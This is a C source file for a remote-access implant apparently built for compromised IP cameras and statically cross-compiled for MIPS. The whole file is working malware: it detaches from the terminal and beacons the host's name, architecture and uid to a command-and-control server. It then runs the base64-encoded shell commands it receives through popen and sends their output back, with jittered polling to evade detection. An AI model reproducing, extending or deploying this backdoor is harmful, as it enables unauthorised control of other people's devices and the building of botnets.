/* Native stage for camera hosts. Static, no libc deps beyond a shell.
 *
 * Talks to the /n/ endpoints of the C2: a per-host token, plain text
 * commands, base64 arguments. Runs shell commands and reports back.
 *
 * Build (see tools/build_agent.sh):
 *   zig cc -Os -static -s -o agent-mipsel agent.c -target mipsel-linux-musl
 */
#include <arpa/inet.h>
#include <errno.h>
#include <netdb.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <time.h>
#include <unistd.h>

#define MAX_CMD 4096
#define MAX_OUT 2000
#define MAX_LINE 512

static const char *B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static int b64enc(const unsigned char *in, int n, char *out) {
    int i = 0, o = 0;
    while (i < n) {
        int r = n - i;
        int a = in[i++], b = i < n ? in[i++] : 0, c = i < n ? in[i++] : 0;
        out[o++] = B64[a >> 2];
        out[o++] = B64[((a & 3) << 4) | (b >> 4)];
        out[o++] = r >= 2 ? B64[((b & 15) << 2) | (c >> 6)] : '=';
        out[o++] = r >= 3 ? B64[c & 63] : '=';
    }
    out[o] = 0;
    return o;
}

static int b64val(char c) {
    const char *p = strchr(B64, c);
    return p ? (int)(p - B64) : -1;
}

static int b64dec(const char *in, char *out, int cap) {
    int bits = 0, acc = 0, o = 0;
    for (; *in && *in != '='; in++) {
        int v = b64val(*in);
        if (v < 0) continue;
        acc = (acc << 6) | v;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            if (o < cap - 1) out[o++] = (char)((acc >> bits) & 0xff);
        }
    }
    out[o] = 0;
    return o;
}

static void urlenc(const char *in, char *out, int cap) {
    static const char *hex = "0123456789ABCDEF";
    int o = 0;
    for (; *in && o < cap - 4; in++) {
        unsigned char c = (unsigned char)*in;
        if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
            (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.' || c == '~')
            out[o++] = (char)c;
        else {
            out[o++] = '%';
            out[o++] = hex[c >> 4];
            out[o++] = hex[c & 15];
        }
    }
    out[o] = 0;
}

/* Minimal HTTP/1.1 GET. Returns body length, -1 on error. */
static int http_get(const char *host, const char *port, const char *path,
                    char *body, int cap) {
    struct addrinfo hints, *res = NULL, *it;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, port, &hints, &res)) return -1;
    int fd = -1;
    for (it = res; it; it = it->ai_next) {
        fd = socket(it->ai_family, it->ai_socktype, it->ai_protocol);
        if (fd < 0) continue;
        if (connect(fd, it->ai_addr, it->ai_addrlen) == 0) break;
        close(fd);
        fd = -1;
    }
    freeaddrinfo(res);
    if (fd < 0) return -1;

    char head[600];
    int hn = snprintf(head, sizeof(head),
                      "GET %s HTTP/1.1\r\nHost: %s:%s\r\nUser-Agent: w\r\n"
                      "Connection: close\r\n\r\n", path, host, port);
    if (send(fd, head, hn, 0) != hn) { close(fd); return -1; }

    char buf[2048];
    int got = 0, total = 0, status = 0, head_done = 0;
    ssize_t n;
    while ((n = recv(fd, buf, sizeof(buf), 0)) > 0) {
        for (ssize_t i = 0; i < n; i++) {
            char c = buf[i];
            if (!head_done) {
                head[got < (int)sizeof(head) - 1 ? got : 0] = c;
                if (got < (int)sizeof(head) - 1) got++;
                head[got] = 0;
                if (strstr(head, "\r\n\r\n")) {
                    head_done = 1;
                    if (sscanf(head, "HTTP/%*d.%*d %d", &status) != 1) status = 0;
                }
            } else if (total < cap - 1) {
                body[total++] = c;
            }
        }
        if (total >= cap - 1) break;
    }
    close(fd);
    body[total] = 0;
    return status == 200 ? total : -1;
}

static int split_url(const char *url, char *host, char *port, char *prefix) {
    const char *p = strstr(url, "://");
    p = p ? p + 3 : url;
    const char *slash = strchr(p, '/');
    const char *colon = strchr(p, ':');
    if (colon && (!slash || colon < slash)) {
        int hlen = (int)(colon - p);
        if (hlen > 250) return -1;
        memcpy(host, p, hlen);
        host[hlen] = 0;
        const char *end = slash ? slash : p + strlen(p);
        int plen = (int)(end - colon - 1);
        if (plen > 5) return -1;
        memcpy(port, colon + 1, plen);
        port[plen] = 0;
    } else {
        const char *end = slash ? slash : p + strlen(p);
        int hlen = (int)(end - p);
        if (hlen > 250) return -1;
        memcpy(host, p, hlen);
        host[hlen] = 0;
        strcpy(port, "80");
    }
    strcpy(prefix, slash ? slash : "/");
    return 0;
}

static void run_shell(const char *cmd, char *out, int cap) {
    char b64[MAX_OUT * 2];
    FILE *pipe = popen(cmd, "r");
    if (!pipe) { strcpy(out, "! popen"); return; }
    int n = (int)fread(b64, 1, MAX_OUT, pipe);
    pclose(pipe);
    while (n > 0 && (b64[n - 1] == '\n' || b64[n - 1] == '\r' || b64[n - 1] == 0)) n--;
    char raw[MAX_OUT * 2];
    b64enc((unsigned char *)b64, n, raw);
    if ((int)strlen(raw) >= cap) raw[cap - 1] = 0;
    strcpy(out, raw);
}

static void base_of(const char *prefix, char *out, int cap) {
    snprintf(out, cap, "%s", prefix);
    int n = (int)strlen(out);
    while (n > 1 && out[n - 1] == '/') out[--n] = 0;
}

static void reply(const char *host, const char *port, const char *prefix,
                  const char *site, const char *key, const char *id,
                  const char *module, char *payload) {
    static char enc_p[MAX_OUT * 3 + 32];
    urlenc(payload, enc_p, sizeof(enc_p));
    char path[MAX_OUT * 4 + 500];
    char enc[32];
    char base[MAX_LINE];
    base_of(prefix, base, sizeof(base));
    urlenc(module, enc, sizeof(enc));
    snprintf(path, sizeof(path), "%s/n/result?site=%s&key=%s&id=%s&m=%s&r=%s",
             base, site, key, id, enc, enc_p);
    char body[64];
    http_get(host, port, path, body, sizeof(body));
}

int main(int argc, char **argv) {
    const char *site = "", *c2 = "", *key = "";
    int interval = 60;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--site") && i + 1 < argc) site = argv[++i];
        else if (!strcmp(argv[i], "--c2") && i + 1 < argc) c2 = argv[++i];
        else if (!strcmp(argv[i], "--key") && i + 1 < argc) key = argv[++i];
        else if (!strcmp(argv[i], "--interval") && i + 1 < argc) interval = atoi(argv[++i]);
    }
    if (!*site || !*c2 || !*key) return 2;
    setsid();

    char host[256], port[8] = "80", prefix[MAX_LINE] = "/";
    if (split_url(c2, host, port, prefix)) return 2;

    struct utsname uts;
    char arch[64] = "?", hostname[64] = "?";
    if (!uname(&uts)) {
        snprintf(arch, sizeof(arch), "%s", uts.machine);
        snprintf(hostname, sizeof(hostname), "%s", uts.nodename);
    }
    char esite[MAX_LINE], earch[128], ehost[128];
    urlenc(site, esite, sizeof(esite));
    urlenc(arch, earch, sizeof(earch));
    urlenc(hostname, ehost, sizeof(ehost));

    char poll[MAX_CMD * 2 + 400], cmds[8192], base[MAX_LINE];
    base_of(prefix, base, sizeof(base));
    for (;;) {
        snprintf(poll, sizeof(poll),
                 "%s/n/poll?site=%s&key=%s&host=%s&arch=%s&uid=%d&os=Linux",
                 base, esite, key, ehost, earch, (int)getuid());
        int n = http_get(host, port, poll, cmds, sizeof(cmds));
        int quit = 0;
        if (n > 0) {
            char *save = NULL;
            for (char *line = strtok_r(cmds, "\n", &save); line;
                 line = strtok_r(NULL, "\n", &save)) {
                char *t1 = strchr(line, '\t');
                if (!t1) continue;
                *t1++ = 0;
                char *t2 = strchr(t1, '\t');
                if (!t2) continue;
                *t2++ = 0;
                char arg[MAX_CMD];
                b64dec(t2, arg, sizeof(arg));
                char out[MAX_OUT * 2 + 300];
                if (!strcmp(t1, "kill")) {
                    b64enc((unsigned char *)"bye", 3, out);
                    quit = 1;
                } else if (!strcmp(t1, "sleep")) {
                    int v = atoi(arg);
                    if (v >= 5 && v <= 3600) interval = v;
                    b64enc((unsigned char *)"ok", 2, out);
                } else {
                    run_shell(arg, out, sizeof(out));
                }
                reply(host, port, prefix, esite, key, line, t1, out);                if (quit) break;
            }
        }
        if (quit) break;
        int jitter = interval / 5;
        if (jitter > 0) {
            srand((unsigned)time(NULL) ^ (unsigned)getpid());
            interval += (rand() % (2 * jitter + 1)) - jitter;
        }
        sleep(interval);
    }
    return 0;
}
